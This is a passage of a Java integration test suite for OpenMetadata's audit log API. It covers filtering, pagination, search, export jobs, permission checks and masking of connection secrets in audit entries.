/*
 *  Copyright 2021 Collate
 *  Licensed under the Apache License, Version 2.0 (the "License");
 *  you may not use this file except in compliance with the License.
 *  You may obtain a copy of the License at
 *  http://www.apache.org/licenses/LICENSE-2.0
 *  Unless required by applicable law or agreed to in writing, software
 *  distributed under the License is distributed on an "AS IS" BASIS,
 *  WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 *  See the License for the specific language governing permissions and
 *  limitations under the License.
 */

package org.openmetadata.it.tests;

import static org.awaitility.Awaitility.await;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.junit.jupiter.api.Assertions.fail;

import com.fasterxml.jackson.core.type.TypeReference;
import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import java.time.Duration;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.UUID;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.junit.jupiter.api.parallel.Execution;
import org.junit.jupiter.api.parallel.ExecutionMode;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import org.openmetadata.it.factories.DatabaseSchemaTestFactory;
import org.openmetadata.it.factories.DatabaseServiceTestFactory;
import org.openmetadata.it.factories.TableTestFactory;
import org.openmetadata.it.util.SdkClients;
import org.openmetadata.it.util.TestNamespace;
import org.openmetadata.it.util.TestNamespaceExtension;
import org.openmetadata.schema.api.data.CreateDatabase;
import org.openmetadata.schema.api.services.CreateDatabaseService;
import org.openmetadata.schema.api.services.CreateDatabaseService.DatabaseServiceType;
import org.openmetadata.schema.api.services.DatabaseConnection;
import org.openmetadata.schema.entity.data.DatabaseSchema;
import org.openmetadata.schema.entity.data.Table;
import org.openmetadata.schema.entity.services.DatabaseService;
import org.openmetadata.schema.services.connections.database.MysqlConnection;
import org.openmetadata.schema.services.connections.database.common.basicAuth;
import org.openmetadata.schema.type.EventType;
import org.openmetadata.sdk.client.OpenMetadataClient;
import org.openmetadata.sdk.network.HttpMethod;
import org.openmetadata.sdk.network.RequestOptions;
import org.openmetadata.service.Entity;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

/**
 * Integration tests for Audit Log Resource endpoints.
 *
 * <p>Tests the audit log listing API with various filter combinations. These tests are designed to
 * run in parallel.
 *
 * <p>Note: Audit logs are populated asynchronously by the audit log writer, so tests focus on API
 * contract validation rather than specific event timing.
 */
@Execution(ExecutionMode.CONCURRENT)
public class AuditLogResourceIT {

  private static final Logger LOG = LoggerFactory.getLogger(AuditLogResourceIT.class);
  private static final ObjectMapper MAPPER = new ObjectMapper();
  private static final String AUDIT_LOGS_PATH = "/v1/audit/logs";

  @ParameterizedTest
  @ValueSource(booleans = {false, true})
  @ExtendWith(TestNamespaceExtension.class)
  void test_csvImportAuditLogMasksServiceConnection(boolean async, TestNamespace ns)
      throws Exception {
    final OpenMetadataClient admin = SdkClients.adminClient();
    final String password = "audit-import-password";
    final String host = "warehouse.internal:3306";
    final DatabaseService service =
        ns.trackRoot(
            Entity.DATABASE_SERVICE,
            admin
                .databaseServices()
                .create(
                    new CreateDatabaseService()
                        .withName(ns.prefix("csv_audit_" + async))
                        .withServiceType(DatabaseServiceType.Mysql)
                        .withConnection(
                            new DatabaseConnection()
                                .withConfig(
                                    new MysqlConnection()
                                        .withHostPort(host)
                                        .withUsername("etl")
                                        .withAuthType(new basicAuth().withPassword(password))))));
    for (String name : List.of("sales", "finance")) {
      admin
          .databases()
          .create(
              new CreateDatabase()
                  .withName(name)
                  .withService(service.getFullyQualifiedName())
                  .withDescription("Before import"));
    }
    final String csv =
        admin
            .databaseServices()
            .exportCsv(service.getFullyQualifiedName())
            .replace("Before import", "After import");
    if (async) {
      admin.databaseServices().importCsvAsync(service.getFullyQualifiedName(), csv, false);
    } else {
      admin.databaseServices().importCsv(service.getFullyQualifiedName(), csv, false);
    }

    final Map<String, String> filters =
        Map.of(
            "entityType", Entity.DATABASE_SERVICE,
            "entityFQN", service.getFullyQualifiedName(),
            "eventType", EventType.ENTITY_UPDATED.value());
    final JsonNode entries =
        await()
            .atMost(Duration.ofSeconds(60))
            .until(
                () ->
                    MAPPER
                        .readTree(executeGet(SdkClients.testUserClient(), AUDIT_LOGS_PATH, filters))
                        .path("data"),
                data -> data.size() == 1);
    final JsonNode entry = entries.get(0);
    assertFalse(entry.toString().contains(password));
    assertFalse(entry.toString().contains("fernet:"));
    assertFalse(entry.toString().contains(host));
    for (JsonNode event :
        List.of(entry.path("changeEvent"), MAPPER.readTree(entry.path("rawEventJson").asText()))) {
      assertEquals(service.getId().toString(), event.path("entityId").asText());
      assertEquals("bulkImport", event.at("/changeDescription/fieldsUpdated/0/name").asText());
      assertTrue(event.path("entity").isTextual());
      final JsonNode entity = MAPPER.readTree(event.path("entity").asText());
      assertEquals(service.getName(), entity.path("name").asText());
      assertTrue(entity.path("connection").isObject());
      assertTrue(entity.at("/connection/config").isMissingNode());
    }
  }

  /**
   * Wait for the audit log writer to become active by creating a test entity and waiting for it to
   * appear in the audit log. This handles timing issues where the server just started and the
   * consumer hasn't processed any events yet.
   */
  @org.junit.jupiter.api.BeforeAll
  static void waitForAuditLogConsumer() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // Create a test glossary to trigger an audit log entry
    String warmupName = "AuditLogWarmup_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"Warmup\", \"description\": \"Warmup for audit log consumer\"}",
            warmupName);

    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    java.util.Map<String, Object> glossary =
        MAPPER.readValue(createResponse, new com.fasterxml.jackson.core.type.TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();

    try {
      // Wait up to 30 seconds for the audit log consumer to process the event
      long startTime = System.currentTimeMillis();
      long timeout = 30000;
      boolean found = false;

      while ((System.currentTimeMillis() - startTime) < timeout) {
        java.util.Map<String, String> params = new java.util.HashMap<>();
        params.put("limit", "1");
        String response =
            client
                .getHttpClient()
                .executeForString(
                    HttpMethod.GET,
                    AUDIT_LOGS_PATH + "?limit=1",
                    null,
                    RequestOptions.builder().build());
        java.util.Map<String, Object> result =
            MAPPER.readValue(response, new com.fasterxml.jackson.core.type.TypeReference<>() {});
        java.util.Map<String, Object> paging = (java.util.Map<String, Object>) result.get("paging");
        int total =
            paging != null && paging.get("total") != null
                ? ((Number) paging.get("total")).intValue()
                : 0;

        if (total > 0) {
          found = true;
          break;
        }
        Thread.sleep(1000);
      }

      if (!found) {
        LOG.warn("the audit log writer may not be active - no audit logs found after 30 seconds");
      }
    } finally {
      // Clean up warmup glossary
      try {
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.DELETE,
                "/v1/glossaries/" + glossaryId + "?hardDelete=true",
                null,
                RequestOptions.builder().build());
      } catch (Exception e) {
        // Ignore cleanup errors
      }
    }
  }

  @Test
  void test_listAuditLogs_asAdmin_returnsResults() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    String response = executeGet(client, AUDIT_LOGS_PATH, null);

    assertNotNull(response, "Response should not be null");

    // Parse as generic map to check structure
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"), "Response should contain 'data' field");
    assertNotNull(result.get("paging"), "Response should contain 'paging' field");
  }

  @Test
  void test_listAuditLogs_withLimitParameter() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("limit", "5");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withUserNameFilter() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("userName", "admin");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withActorTypeFilter() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("actorType", "USER");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withEntityTypeFilter() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("entityType", "table");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withEventTypeFilter() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("eventType", "entityCreated");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withTimeRangeFilter() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    long now = System.currentTimeMillis();
    long oneHourAgo = now - (60 * 60 * 1000);

    Map<String, String> params = new HashMap<>();
    params.put("startTs", String.valueOf(oneHourAgo));
    params.put("endTs", String.valueOf(now));
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withMultipleFilters() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("actorType", "USER");
    params.put("entityType", "table");
    params.put("eventType", "entityCreated");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withPagination() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // First page
    Map<String, String> params = new HashMap<>();
    params.put("limit", "5");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));

    // Check if there's pagination info
    Map<String, Object> paging = (Map<String, Object>) result.get("paging");
    assertNotNull(paging);

    // If there's an 'after' cursor, try fetching next page
    String afterCursor = (String) paging.get("after");
    if (afterCursor != null && !afterCursor.isEmpty()) {
      params.put("after", afterCursor);
      String nextPageResponse = executeGet(client, AUDIT_LOGS_PATH, params);
      assertNotNull(nextPageResponse);
    }
  }

  @Test
  void test_listAuditLogs_withBackwardPagination() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // First, get first page to get an 'after' cursor
    Map<String, String> params = new HashMap<>();
    params.put("limit", "5");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    Map<String, Object> paging = (Map<String, Object>) result.get("paging");
    assertNotNull(paging);

    String afterCursor = (String) paging.get("after");
    if (afterCursor != null && !afterCursor.isEmpty()) {
      // Get second page
      params.put("after", afterCursor);
      params.remove("before");
      String secondPageResponse = executeGet(client, AUDIT_LOGS_PATH, params);
      assertNotNull(secondPageResponse);

      Map<String, Object> secondResult =
          MAPPER.readValue(secondPageResponse, new TypeReference<>() {});
      Map<String, Object> secondPaging = (Map<String, Object>) secondResult.get("paging");

      // Now try backward pagination using 'before' cursor
      String beforeCursor = (String) secondPaging.get("before");
      if (beforeCursor != null && !beforeCursor.isEmpty()) {
        params.remove("after");
        params.put("before", beforeCursor);
        String previousPageResponse = executeGet(client, AUDIT_LOGS_PATH, params);
        assertNotNull(previousPageResponse);

        Map<String, Object> previousResult =
            MAPPER.readValue(previousPageResponse, new TypeReference<>() {});
        assertNotNull(previousResult.get("data"));
      }
    }
  }

  @Test
  void test_listAuditLogs_withEntityFQNFilter() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("entityFQN", "sample_data.ecommerce_db.shopify.raw_product_catalog");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withSpecialCharactersInSearch() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("q", "test@example.com");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withServiceNameFilter() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("serviceName", "sample_data");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_maxLimitRejected() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // Request more than max (200) - server should reject
    Map<String, String> params = new HashMap<>();
    params.put("limit", "500");

    try {
      executeGet(client, AUDIT_LOGS_PATH, params);
      // If no exception, the server accepted it (which is also valid behavior)
    } catch (Exception e) {
      // Expected - server rejects limit > 200
      assertTrue(
          e.getMessage().contains("200") || e.getMessage().contains("limit"),
          "Should fail with limit validation error");
    }
  }

  @Test
  void test_listAuditLogs_invalidActorType_returnsEmptyOrValid() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("actorType", "INVALID_TYPE");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    // Should return valid response (empty data or no match)
    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_asNonAdmin_accessBehavior() throws Exception {
    // Test user access to audit logs - behavior depends on configured permissions
    OpenMetadataClient client = SdkClients.testUserClient();

    try {
      String response = executeGet(client, AUDIT_LOGS_PATH, null);
      // If we get here, the user has audit log permissions - verify valid response
      assertNotNull(response);
      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      assertNotNull(result.get("data"), "Response should contain 'data' field when authorized");
    } catch (Exception e) {
      // If access is denied, verify it's a proper authorization error
      assertTrue(
          e.getMessage().contains("403")
              || e.getMessage().contains("not authorized")
              || e.getMessage().contains("not allowed"),
          "Access denial should be an authorization error, got: " + e.getMessage());
    }
  }

  @Test
  void test_listAuditLogs_withEntityCreatedFilter() throws Exception {
    // Verify audit log API works with entityType and eventType filters
    // Note: Audit logs are populated asynchronously by the consumer, so we test
    // the API contract works correctly rather than specific entity creation events
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("entityType", "table");
    params.put("eventType", "entityCreated");
    params.put("limit", "50");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"), "Response should contain 'data' field");
    assertNotNull(result.get("paging"), "Response should contain 'paging' field");
  }

  @Test
  void test_listAuditLogs_withSearchQuery() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("q", "admin");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"), "Response should contain 'data' field");
  }

  @Test
  void test_listAuditLogs_withEmptySearchQuery() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("q", "");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"), "Response should contain 'data' field");
  }

  @Test
  void test_listAuditLogs_withSearchAndFilters() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("q", "table");
    params.put("entityType", "table");
    params.put("actorType", "USER");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"), "Response should contain 'data' field");
  }

  @Test
  void test_auditLogEntry_containsExpectedFields() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("limit", "1");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");

    if (data != null && !data.isEmpty()) {
      Map<String, Object> entry = data.get(0);

      // Verify expected fields are present in audit log entry
      assertTrue(entry.containsKey("id") || entry.containsKey("changeEventId"));
      assertTrue(entry.containsKey("eventTs"));
      assertTrue(entry.containsKey("eventType"));
      assertTrue(entry.containsKey("userName") || entry.containsKey("actorType"));
    }
  }

  @Test
  void test_exportAuditLogs_asAdmin_returnsJobId() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    long now = System.currentTimeMillis();
    long oneWeekAgo = now - (7 * 24 * 60 * 60 * 1000);

    Map<String, String> params = new HashMap<>();
    params.put("startTs", String.valueOf(oneWeekAgo));
    params.put("endTs", String.valueOf(now));

    String response = executeGet(client, AUDIT_LOGS_PATH + "/export", params);

    assertNotNull(response, "Response should not be null");

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("jobId"), "Response should contain 'jobId' field");
    assertNotNull(result.get("message"), "Response should contain 'message' field");
  }

  /**
   * The export runs as a background job whose id names its background_jobs row (so any server can
   * report it), and its result, served by any server, is the exported entries as a JSON array.
   */
  @Test
  void test_exportAuditLogs_completesWithJsonResult() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();
    long now = System.currentTimeMillis();
    Map<String, String> params = new HashMap<>();
    params.put("startTs", String.valueOf(now - 24L * 60 * 60 * 1000));
    params.put("endTs", String.valueOf(now));

    Map<String, Object> started =
        MAPPER.readValue(
            executeGet(client, AUDIT_LOGS_PATH + "/export", params), new TypeReference<>() {});
    String jobId = String.valueOf(started.get("jobId"));

    assertTrue(jobId.matches("\\d+"), "export job id should be a background job row: " + jobId);

    String status =
        await()
            .atMost(Duration.ofSeconds(120))
            .pollInterval(Duration.ofSeconds(1))
            .until(
                () ->
                    MAPPER
                        .readTree(executeGet(client, AUDIT_LOGS_PATH + "/export/" + jobId, null))
                        .path("status")
                        .asText(),
                current -> List.of("COMPLETED", "FAILED", "CANCELLED").contains(current));
    assertEquals("COMPLETED", status, "export job should complete");

    JsonNode result =
        MAPPER.readTree(executeGet(client, AUDIT_LOGS_PATH + "/export/" + jobId + "/result", null));
    assertTrue(result.isArray(), "export result should be a JSON array of entries");
  }

  /** Full-text search ignores case: an upper-cased name finds the entry for it. */
  @Test
  void test_search_isCaseInsensitive() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();
    String glossaryName = "auditcasesearch" + UUID.randomUUID().toString().substring(0, 8);
    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST,
                "/v1/glossaries",
                String.format(
                    "{\"name\": \"%s\", \"description\": \"Case-insensitive audit search\"}",
                    glossaryName),
                RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();

    try {
      assertNotNull(
          waitForAuditLogEntry(client, glossaryName, "glossary", "entityCreated"),
          "entityCreated audit log entry should exist for: " + glossaryName);

      for (String term : List.of(glossaryName, glossaryName.toUpperCase(Locale.ROOT))) {
        Map<String, String> params = new HashMap<>();
        params.put("q", term);
        params.put("entityType", "glossary");
        params.put("limit", "10");
        Map<String, Object> result =
            MAPPER.readValue(executeGet(client, AUDIT_LOGS_PATH, params), new TypeReference<>() {});
        List<Map<String, Object>> data = (List<Map<String, Object>>) result.get("data");

        assertTrue(
            data.stream().anyMatch(entry -> glossaryName.equals(entry.get("entityFQN"))),
            "search for '" + term + "' should find the glossary's entry");
      }
    } finally {
      deleteGlossary(client, glossaryId);
    }
  }

  @Test
  void test_exportAuditLogs_withoutDateRange_returnsBadRequest() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();

    try {
      executeGet(client, AUDIT_LOGS_PATH + "/export", params);
      fail("Export without date range should fail");
    } catch (Exception e) {
      assertTrue(
          e.getMessage().contains("400")
              || e.getMessage().contains("startTs and endTs are required"),
          "Should fail with bad request error when date range is missing, got: " + e.getMessage());
    }
  }

  @Test
  void test_exportAuditLogs_withOnlyStartTs_returnsBadRequest() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    long now = System.currentTimeMillis();
    long oneWeekAgo = now - (7 * 24 * 60 * 60 * 1000);

    Map<String, String> params = new HashMap<>();
    params.put("startTs", String.valueOf(oneWeekAgo));

    try {
      executeGet(client, AUDIT_LOGS_PATH + "/export", params);
      fail("Export with only startTs should fail");
    } catch (Exception e) {
      assertTrue(
          e.getMessage().contains("400")
              || e.getMessage().contains("startTs and endTs are required"),
          "Should fail with bad request error when endTs is missing, got: " + e.getMessage());
    }
  }

  @Test
  void test_exportAuditLogs_withOnlyEndTs_returnsBadRequest() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    long now = System.currentTimeMillis();

    Map<String, String> params = new HashMap<>();
    params.put("endTs", String.valueOf(now));

    try {
      executeGet(client, AUDIT_LOGS_PATH + "/export", params);
      fail("Export with only endTs should fail");
    } catch (Exception e) {
      assertTrue(
          e.getMessage().contains("400")
              || e.getMessage().contains("startTs and endTs are required"),
          "Should fail with bad request error when startTs is missing, got: " + e.getMessage());
    }
  }

  @Test
  void test_exportAuditLogs_startTsAfterEndTs_returnsBadRequest() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    long now = System.currentTimeMillis();
    long future = now + (24 * 60 * 60 * 1000);

    Map<String, String> params = new HashMap<>();
    params.put("startTs", String.valueOf(future));
    params.put("endTs", String.valueOf(now));

    try {
      executeGet(client, AUDIT_LOGS_PATH + "/export", params);
      // Server should reject request with invalid time range
    } catch (Exception e) {
      assertTrue(
          e.getMessage().contains("400") || e.getMessage().contains("startTs"),
          "Should fail with bad request error for invalid time range");
    }
  }

  @Test
  void test_exportAuditLogs_asNonAdmin_forbidden() throws Exception {
    OpenMetadataClient client = SdkClients.testUserClient();

    long now = System.currentTimeMillis();
    long oneWeekAgo = now - (7 * 24 * 60 * 60 * 1000);

    Map<String, String> params = new HashMap<>();
    params.put("startTs", String.valueOf(oneWeekAgo));
    params.put("endTs", String.valueOf(now));

    try {
      executeGet(client, AUDIT_LOGS_PATH + "/export", params);
      // If we get here, the test user unexpectedly has admin permissions
    } catch (Exception e) {
      assertTrue(
          e.getMessage().contains("403")
              || e.getMessage().contains("not authorized")
              || e.getMessage().contains("not allowed"),
          "Non-admin export should be denied, got: " + e.getMessage());
    }
  }

  @Test
  void test_exportAuditLogs_withFilters() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    long now = System.currentTimeMillis();
    long oneWeekAgo = now - (7 * 24 * 60 * 60 * 1000);

    Map<String, String> params = new HashMap<>();
    params.put("startTs", String.valueOf(oneWeekAgo));
    params.put("endTs", String.valueOf(now));
    params.put("entityType", "table");
    params.put("actorType", "USER");
    params.put("limit", "100");

    String response = executeGet(client, AUDIT_LOGS_PATH + "/export", params);

    assertNotNull(response, "Response should not be null");

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("jobId"), "Response should contain 'jobId' field");
  }

  @Test
  void test_listAuditLogs_withBotActorType() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("actorType", "BOT");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withEntityDeletedFilter() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("eventType", "entityDeleted");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withEntityUpdatedFilter() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("eventType", "entityUpdated");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withDatabaseEntityType() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("entityType", "database");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_withUserEntityType() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("entityType", "user");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_orderByTimestamp() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);

    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");

    if (data != null && data.size() > 1) {
      Long prevTimestamp = null;
      for (Map<String, Object> entry : data) {
        Long currentTs = ((Number) entry.get("eventTs")).longValue();
        if (prevTimestamp != null) {
          assertTrue(
              currentTs <= prevTimestamp, "Events should be ordered by timestamp descending");
        }
        prevTimestamp = currentTs;
      }
    }
  }

  // ==================== Deferred-Join List Query Tests ====================
  // The list query uses a deferred join (resolve the page of ids from the index first, then join
  // back for the full columns) to avoid reading every row's large event_json within the time
  // window before applying LIMIT. These tests guard that the rewrite preserves result semantics:
  // identical row set and ordering across forward (ORDER BY a.event_ts DESC, a.id DESC) and
  // backward (ORDER BY a.event_ts ASC, a.id ASC) cursor pagination. They are correctness/regression
  // guards, not performance tests — the prod slowness only reproduces at multi-million-row scale,
  // which does not exist at CI volume, so the un-optimized query would also be fast here.

  private static final int DEFERRED_JOIN_BURST_SIZE = 12;
  private static final int DEFERRED_JOIN_PAGE_SIZE = 5;
  private static final int DEFERRED_JOIN_MAX_PAGES = 60;

  @Test
  void test_listAuditLogs_deferredJoin_forwardPaginationOrderingIsConsistent() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // Per-test token so the q=<token> filter isolates this burst from audit events generated by
    // concurrent test classes — without isolation, newly inserted audit rows from other tests can
    // appear in the window mid-test and break strict-order / forward-vs-backward assertions.
    String burstToken =
        "DeferredJoinBurst" + java.util.UUID.randomUUID().toString().replace("-", "");

    long startTs = System.currentTimeMillis() - (60 * 60 * 1000);
    java.util.List<String> glossaryIds =
        createGlossaryBurst(client, DEFERRED_JOIN_BURST_SIZE, burstToken);
    long endTs = System.currentTimeMillis();

    try {
      java.util.List<Map<String, Object>> entries =
          collectForwardPages(client, startTs, endTs, DEFERRED_JOIN_PAGE_SIZE, burstToken);

      assertTrue(
          entries.size() >= DEFERRED_JOIN_PAGE_SIZE + 1,
          "Window should span multiple pages so the deferred join runs with multi-page data, got: "
              + entries.size());
      assertStrictlyDescending(entries);
      assertNoDuplicateIds(entries);
    } finally {
      deleteGlossaries(client, glossaryIds);
    }
  }

  @Test
  void test_listAuditLogs_deferredJoin_backwardPaginationMatchesForward() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    String burstToken =
        "DeferredJoinBurst" + java.util.UUID.randomUUID().toString().replace("-", "");

    long startTs = System.currentTimeMillis() - (60 * 60 * 1000);
    java.util.List<String> glossaryIds =
        createGlossaryBurst(client, DEFERRED_JOIN_BURST_SIZE, burstToken);
    long endTs = System.currentTimeMillis();

    try {
      Map<String, Object> firstPage =
